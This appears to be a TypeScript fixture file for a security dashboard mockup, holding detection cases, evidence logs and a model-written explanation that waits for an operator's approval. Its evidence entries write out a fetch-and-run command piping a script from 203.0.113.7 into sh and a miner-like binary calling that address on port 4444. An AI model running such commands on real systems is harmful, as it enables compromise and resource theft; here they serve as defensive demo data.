import type { CaseAnswer, CaseView, DecisionsView, SealedCase, WaitingCase } from '../api/pending/desk'
import { CHECKOUT } from './ledger-events'
import { KILLED_EXEC_ID } from './ledger-tree'

/** The two cases of the Decisions mockup (Decisions:98-99); the overview's desk shows the same two. */
export const WAITING: WaitingCase[] = [
  {
    id: '0142',
    label: 'Case 0142',
    to: '/decisions/0142',
    at: '2026-11-25T14:02:11.482Z',
    severity: 'critical',
    title: 'A downloaded binary was executed and called out',
    command: '/tmp/.x/kworkerd --pool 203.0.113.7:4444',
    action: 'Isolate checkout-api',
    confidence: 0.94,
    uncertain: false,
  },
  {
    id: '0141',
    label: 'Case 0141',
    to: '/decisions/0141',
    at: '2026-11-25T14:00:37.105Z',
    severity: 'medium',
    title: 'Someone opened an interactive shell in a container',
    command: '/bin/bash -il',
    action: 'Keep observing',
    confidence: 0.52,
    uncertain: true,
  },
]

const sealed = (
  verdict: SealedCase['verdict'],
  id: string,
  at: string,
  title: string,
  reason: string,
  action: string,
  by: string,
): SealedCase => ({ id, verdict, at, title, reason, action, by })

/** The six cases sealed in the last 7 days (Decisions:102-107). */
const SEALED: SealedCase[] = [
  sealed('approved', '0140', '2026-11-24T22:18:04Z', 'A package manager ran inside payments-db', 'Not expected in a database container.', 'Isolated payments-db', 'Operator'),
  sealed('rejected', '0139', '2026-11-24T16:02:51Z', 'An SSH private key was read by a backup job', 'Known job. Drafted a policy instead.', 'Nothing done', 'Operator'),
  sealed('approved', '0137', '2026-11-23T09:40:12Z', 'A shell started from the web server', 'Matches the same campaign as 0131.', 'Killed pid 40112', 'Operator'),
  sealed('rejected', '0136', '2026-11-22T19:25:33Z', 'Outbound connection to an unlisted port', 'Health probe of the new load balancer.', 'Nothing done', 'Night shift'),
  sealed('approved', '0133', '2026-11-21T11:03:47Z', 'A setuid binary appeared under /tmp', 'No legitimate reason for it.', 'Isolated build-runner', 'Operator'),
  sealed('rejected', '0131', '2026-11-20T03:51:09Z', 'A shell started from the web server', 'Evidence was thin at the time.', 'Kept observing', 'Night shift'),
]

/** The Decisions screen of the mockup (Decisions:30, 98-107). */
export const DECISIONS: DecisionsView = {
  summary: [
    'Two cases are waiting for your seal. In the last 7 days, 212 events reached a graph: 201 were closed by the graph alone and 11 came to a person.',
  ],
  waiting: WAITING,
  sealed: SEALED,
}

/** Case 0142 of the mockup (DecisionDetail:25-158). */
export const CASE_0142: CaseView = {
  id: '0142',
  label: 'Case 0142',
  status: 'waiting',
  severity: 'critical',
  openedAt: '2026-11-25T14:02:11.482Z',
  container: 'checkout-api',
  host: 'lab-vm-01',
  title: 'A downloaded binary was executed and called out',
  command: '/tmp/.x/kworkerd --pool 203.0.113.7:4444',
  // The mockup's text nodes (DecisionDetail:44): every reference splits the sentence.
  explanation: [
    'A shell inside checkout-api fetched a script from 203.0.113.7 and ran it ',
    { ref: 1 },
    ' ',
    { ref: 2 },
    '. The script put a program in /tmp, made it executable ',
    { ref: 3 },
    ' and started it ',
    { ref: 4 },
    '. That program called back to the same address on port 4444 ',
    { ref: 5 },
    '. The kernel policy ',
    { link: 'tmp-binary-connect', to: '/policies/tmp-binary-connect', code: true },
    ' killed it at once, but the container that let this happen is still running with its network intact.',
  ],
  explanationNote: "The numbers point to the entries below. This is the model's reading: check it against them.",
  confidence: { value: 0.94, note: 'One judgment on the route. Actions that cut a container off need 0.90 or more.' },
  graph: { label: 'Graph exec-in-container, revision 7', to: '/graphs' },
  steps: [
    {
      kind: 'Read from the event',
      question: 'Is the binary part of the container image?',
      answer: 'No',
      note: '/tmp/.x/kworkerd is not among the files of registry.example/checkout-api:2.4.1.',
    },
    {
      kind: 'Judged by jev 1.13.0',
      question: 'Was it downloaded from the network and then executed?',
      probability: 0.94,
      low: 0.15,
      high: 0.85,
      note: 'curl fetched x.sh from 203.0.113.7, a shell ran it, and the binary appeared 0.6 seconds later.',
    },
    {
      kind: 'Read from the event',
      question: 'Did it open a connection to the outside?',
      answer: 'Yes',
      note: 'tcp_connect to 203.0.113.7:4444, the same address the script came from.',
    },
    {
      kind: 'Proposed action',
      question: 'Isolate the container',
      target: 'checkout-api 9c41d07be2a1',
      note: 'Cuts its network and leaves it running for inspection. It can be undone.',
    },
  ],
  backing: { text: '4 of 4 claims are backed by an entry', tone: 'success' },
  // DecisionDetail:170-174: the shell's line is the attention colour, the rest the danger colour.
  evidence: [
    { n: 1, at: '2026-11-25T14:02:10.855Z', kind: 'exec', text: '/bin/sh -c curl -fsSL http://203.0.113.7/x.sh | sh', pid: 52699, severity: 'medium' },
    { n: 2, at: '2026-11-25T14:02:10.861Z', kind: 'exec', text: '/usr/bin/curl -fsSL http://203.0.113.7/x.sh', pid: 52706, severity: 'high' },
    { n: 3, at: '2026-11-25T14:02:11.120Z', kind: 'exec', text: '/bin/chmod +x /tmp/.x/kworkerd', pid: 52712, severity: 'high' },
    { n: 4, at: '2026-11-25T14:02:11.480Z', kind: 'exec', text: '/tmp/.x/kworkerd --pool 203.0.113.7:4444', pid: 52714, severity: 'critical' },
    { n: 5, at: '2026-11-25T14:02:11.482Z', kind: 'kprobe', text: 'tcp_connect 203.0.113.7:4444', pid: 52714, severity: 'critical' },
  ],
  evidenceNote: 'These entries can be forged by a process running as root on this host. The command lines are written by the processes themselves.',
  ask: {
    draft: 'Did anything else run from /tmp in this container today?',
    answers: [
      {
        question: 'Where did x.sh come from?',
        answer: [
          'From 203.0.113.7 over plain HTTP, fetched by curl, pid 52706 ',
          { ref: 2 },
          '. No name lookup was recorded before it, so the address was used directly.',
        ],
      },
    ],
    note: 'It answers only from the ledger of this host, and it cannot act: every action still needs your seal.',
  },
  seal: {
    note: 'Nothing happens to the container until you decide. If you leave this open, it keeps running with its network intact.',
    reasonDraft: 'Unknown binary fetched and run from /tmp, calling the address it came from.',
    approveLabel: 'Approve and isolate',
    lineageTo: `/tree/${CHECKOUT}?process=${encodeURIComponent(KILLED_EXEC_ID)}`,
  },
  canSeal: true,
}

/** What the language model answers about case 0142 in the fixtures, whatever the question. */
export const answerFor = (question: string): CaseAnswer => ({
  question,
  answer: ['Only /tmp/.x/kworkerd, pid 52714 ', { ref: 4 }, '. No other program was started from /tmp in this container today.'],
})
